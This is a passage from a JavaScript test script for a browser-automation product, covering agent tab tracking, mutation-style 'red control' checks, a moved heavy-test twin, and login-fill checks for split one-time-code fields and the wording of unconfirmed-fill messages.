    await sleepD(3); w5d.moveTab('person-tab-act', { profileId: T.profileId }); const f2 = w5d.rememberedTabOf(T);
    await sleepD(3); w5d.noteActiveTab(T, tidS); const f3 = w5d.rememberedTabOf(T);
    {
      const staleSrc = anchored(bdD, '    return m && m.tid && Number.isInteger(m.moveSeq) && tabEpochOf(pid, target && target.browserKey).seq <= m.moveSeq && tabs.some((x) => x.targetId === m.tid) ? m.tid : null;', '    return m && m.tid && tabs.some((x) => x.targetId === m.tid) ? m.tid : null;', 'B-21cc control: the frame note\'s tab after a mover');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', staleSrc, 'frame-stale'));
      await sleepD(3); w.noteActiveTab(T, tidO); await sleepD(3); w.moveTab('person-tab-act', { profileId: T.profileId });
      const stale = w.rememberedTabOf(T);
      w.shutdown();
      ok(stale === tidO, 'RED CONTROL (r2849 (5)): the ack trusted after a mover names a tab the driver may have left — the frame note\'s leg below can go red', { stale });
    }
    // row B-b134: IN A CONVERSATION'S OWN BROWSER a standing view's tab is its whole scope (production's setTabsOf), so the note above answers THAT
    // tab; asked for a person (the view's own opening, a press, the ask's card) every tab of it is the agent's: the one it works in
    {
      const w = await worldD(Dm), E = { ...T, ephemeral: true }; w.setTabsOf(() => [tidS]);
      await sleepD(3); w.moveTab('person-tab-act', { profileId: T.profileId }); await sleepD(3); w.noteActiveTab(T, tidO);
      const own = { note: w.rememberedTabOf(E), person: w.rememberedTabOf(E, { own: true }), shared: w.rememberedTabOf(T, { own: true }) };
      await sleepD(3); w.moveTab('tab-verb', { browserKey: T.browserKey }); own.moved = w.rememberedTabOf(E, { own: true });
      w.shutdown();
      ok(own.person === tidO && own.moved === null, 'row B-b134: in a conversation\'s own browser the hub names a person the tab the agent works in, whatever tab a view stands on — and none after a mover', own);
      ok(own.note === tidS && own.shared === tidS, 'RED, as a fact (the scope asked as the frame note asks it): it names the tab the view stands on; a browser that others may hold keeps that scope for a person too', own);
    }
    fkD.closeTarget(tidO); await sleepD(80);
    const f4 = w5d.rememberedTabOf(T);
    w5d.shutdown();
    ok(f0 === null && f1 === tidO && f2 === null && f3 === tidS && f4 === tidS, 'B-21cc (r2849 (5)): the snapshot\'s frame note is asked of a tab the watch knows WITHOUT a read — the last tab ack while no mover followed it, or the conversation\'s only tab; two tabs and no such ack, or a mover after it ⇒ none: silent rather than wrong', { f0, f1, f2, f3, f4 });
    for (const r of copiesCensus(MD.files, MD.dir, REPO, { label: 'B-21cc r2849 controls: ' })) ok(verdictOf(r.pass), r.name, r.detail);
  } finally {
    for (const w of wsD) { try { w.shutdown(); } catch { } }
    LF?.clearAllFilledSecrets?.();
    engD.close();
    await fkD.close();
    endAndRemove(ROOT4D);
  }
}

// ── §T THE HEAVY TWIN HOLDS ⑤ (B-7e49, lane bl-tests-a, 主开发 r6517: a leg cannot fall between the two files) ─────────────
// The ⑤ block (the eighteen named RED mutants, the round-24 proofs, the round-28 nails and the round-29 / round-30 nail children with
// their spawns) moved VERBATIM to the heavy twin scripts/test-browser-login-reds.mjs: 6.0 of this file's 14.1 s in the never-lined
// probe 5840ab0c8. This file runs none of it (each line below is here once: in this list).
console.log('§T the heavy twin holds ⑤');
{
  const twinRel = 'scripts/test-browser-login-reds.mjs';
  const twin = fs.existsSync(path.join(REPO, twinRel)) ? fs.readFileSync(path.join(REPO, twinRel), 'utf8') : '';
  const here = fs.readFileSync(new URL(import.meta.url), 'utf8');
  const MOVED = ["const LF_M1 = m1LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m1LfSrc, 'origin-gate-removed') : null;", "await runR28LoginNails({ repoDir: REPO, ok, MUT });", "replayNailChild(r30Child, runR30LoginNails);", "for (const r of copiesCensus(MUT.files, MUT.dir, REPO, { minCopies: 34 })) {", "const r29ChildPromise = spawnNailChild('scripts/fixtures/r29-login-nails.mjs');"];
  const holds = (t) => MOVED.every((h) => t.split(h).length === 2);
  ok(gateOf(holds(twin)) && verdictOf(MOVED.every((h) => here.split(h).length === 2)), '§T the heavy twin holds ⑤ — the origin-gate mutant, the round-28 nails, the round-30 child, the copies\' census, the round-29 child\'s spawn — and this file runs none of it',
    MOVED.map((h) => `${twin.split(h).length - 1} in the twin, ${here.split(h).length - 1} here: ${h.slice(0, 50)}`).join(' | '));
  ok(verdictOf(/\{ name: 'test-browser-login-reds', tier: 'heavy',/.test(fs.readFileSync(path.join(REPO, 'scripts/ci.mjs'), 'utf8'))), '§T the twin is a HEAVY row of the tier');
  const planted = twin.replace(MOVED[1], '');   // RED CONTROL, judged on its witness (r5135 law 1): the plant is in force only if it took the line out
  if (planted === twin) ok(false, '§T RED CONTROL: its plant took the round-28 nails out of the twin', 'the plant was not in force — the twin holds no such line; nothing judged');
  else ok(!holds(planted), 'RED CONTROL — a twin without the round-28 nails is no longer the moved ⑤: §T goes red');
}

// B-33da (主开发 r8273 / r8277): a code field split into boxes, by FACTS — and the third outcome's words (PURE; the page legs are
// test-vault-login-chrome's, the real kernel's measure test-vault-focus-pin-kernel's)
console.log('B-33da: a code split into boxes (the facts) and the third outcome');
{
  const SV = LF && LF.splitForValue;
  const f6 = { split: true, first: true, count: 6, otp: false };
  ok(typeof SV === 'function' && SV(f6, 6) === true && SV({ ...f6, otp: true }, 8) === true && SV(f6, 8) === false && SV({ ...f6, first: false }, 6) === false
    && SV({ ...f6, count: 1 }, 1) === false && SV({ ...f6, count: 13 }, 13) === false && SV({ ...f6, split: false }, 6) === false && SV(null, 6) === false,
    'the split group: the FIRST box, 2–12 boxes, their count the value\'s length or the one-time-code hint — a lone field, a later box, a count that does not fit is not split');
  // RED (r8303's reader: a red of the PRODUCT, not a local copy): the module compiled with «the first box» cut from its judgement
  const LFP = path.join(REPO, 'src/server/browser-login-fill.js'), LFT = fs.readFileSync(LFP, 'utf8');
  const cutFirst = "return !!(f && f.split === true && f.first === true && Number.isInteger(n)";
  const Mod33 = require('module'), m33 = new Mod33(LFP, null); m33.filename = LFP; m33.paths = Mod33._nodeModulePaths(path.dirname(LFP));
  if (LFT.split(cutFirst).length === 2) m33._compile(LFT.replace(cutFirst, "return !!(f && f.split === true && Number.isInteger(n)"), LFP);
  ok(LFT.split(cutFirst).length === 2 && m33.exports.splitForValue({ ...f6, first: false }, 6) === true, 'RED (the product with the first box not asked): the third box of six read as split — the leg above is red on it');
  const other = BL.unconfirmedWords({ site: 'other', origin: 'https://elsewhere.example' }), same = BL.unconfirmedWords({ site: 'same', origin: 'https://a.example' }), unk = BL.unconfirmedWords({});
  ok(/ANOTHER site/.test(other) && other.includes('«https://elsewhere.example»') && /may have been sent there/.test(other) && /still on «https:\/\/a\.example»/.test(same) && /could not be read/.test(unk)
    && [other, same, unk].every((t) => /read the page/.test(t) && /do not ask a person to type it again/.test(t) && !/wiped|refused|nothing was typed/.test(t)),
    'the third outcome\'s words: typed, not confirmed — ANOTHER site said plainly by its origin (the value may have been sent there), the same site, or a place not read; each: read the page, never a person\'s retype; never «wiped», «refused» or «nothing was typed»', { other, same, unk });
  const long = BL.unconfirmedWords({ site: 'other', origin: 'x'.repeat(500) + '\u0007' });
  ok(!long.includes('\u0007') && long.length < 500, 'another party\'s origin is bounded and stripped of control characters', long.length);
  ok(BL.REFUSALS.includes('login_fill_unconfirmed') && /login_fill_unconfirmed: 409/.test(fs.readFileSync(path.join(REPO, 'src/routes/browser.js'), 'utf8')), 'the code is named (REFUSALS) and the route\'s STATUS table carries it (409)');
}

console.log(fail ? `\nFAIL (${fail} failed, ${pass} passed)` : `\nALL PASS (${pass})`);
process.exit(fail ? 1 : 0);
